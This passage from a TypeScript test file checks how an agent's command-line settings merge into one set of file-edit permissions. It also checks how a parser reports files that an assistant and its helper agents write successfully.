  const all = claudeMergeArgs([...claudeReadOnlyArgs({ ...lead, configDir: "/h/.claude" }), ...claudeTokenArgs(lead)])
  expect(all.filter((arg) => arg === "--settings")).toHaveLength(1)
  const merged = JSON.parse(all[all.indexOf("--settings") + 1]!) as { idleCompaction: boolean; permissions: { allow: string[]; deny: string[]; blockWritesOutsideWorkingDirectories: boolean } }
  expect(merged.permissions.allow).toEqual(["Edit(//h/.claude/projects/-h-desk/memory/**)", "Edit(//h/desk/notes/**)", "Write(//h/desk/notes/**)"])
  expect(merged.permissions.deny).toEqual(["Edit(//h/desk/**)", ...CLAUDE_UNUSED_TOOLS])
  expect(merged.permissions.blockWritesOutsideWorkingDirectories).toBe(true)
  expect(merged.idleCompaction).toBe(false)
})

test("a file write that succeeds reports its file, a helper's too; a failed one does not", () => {
  const call = (id: string, name: string, file: string, parent: string | null = null) => JSON.stringify({ type: "assistant", parent_tool_use_id: parent, message: { content: [{ type: "tool_use", id, name, input: { file_path: file, old_string: "a", new_string: "b" } }] } })
  const result = (id: string, error: boolean, parent: string | null = null) => JSON.stringify({ type: "user", parent_tool_use_id: parent, message: { content: [{ type: "tool_result", tool_use_id: id, content: "ok", is_error: error }] } })
  const wrote = (line: string) => readClaudeLine(line).events.filter((event) => event.kind === "wrote")
  expect(wrote(call("w1", "Edit", "/work/docs/plan.md"))).toEqual([])
  expect(wrote(result("w1", false))).toEqual([{ kind: "wrote", paths: ["/work/docs/plan.md"] }])
  readClaudeLine(call("w2", "Write", "/work/page.html", "agent_1"))
  expect(wrote(result("w2", false, "agent_1"))).toEqual([{ kind: "wrote", paths: ["/work/page.html"] }])
  readClaudeLine(call("w3", "Edit", "/work/gone.md"))
  expect(wrote(result("w3", true))).toEqual([])
  readClaudeLine(JSON.stringify({ type: "assistant", message: { content: [{ type: "tool_use", id: "r1", name: "Read", input: { file_path: "/work/read.md" } }] } }))
  expect(wrote(result("r1", false))).toEqual([])
})
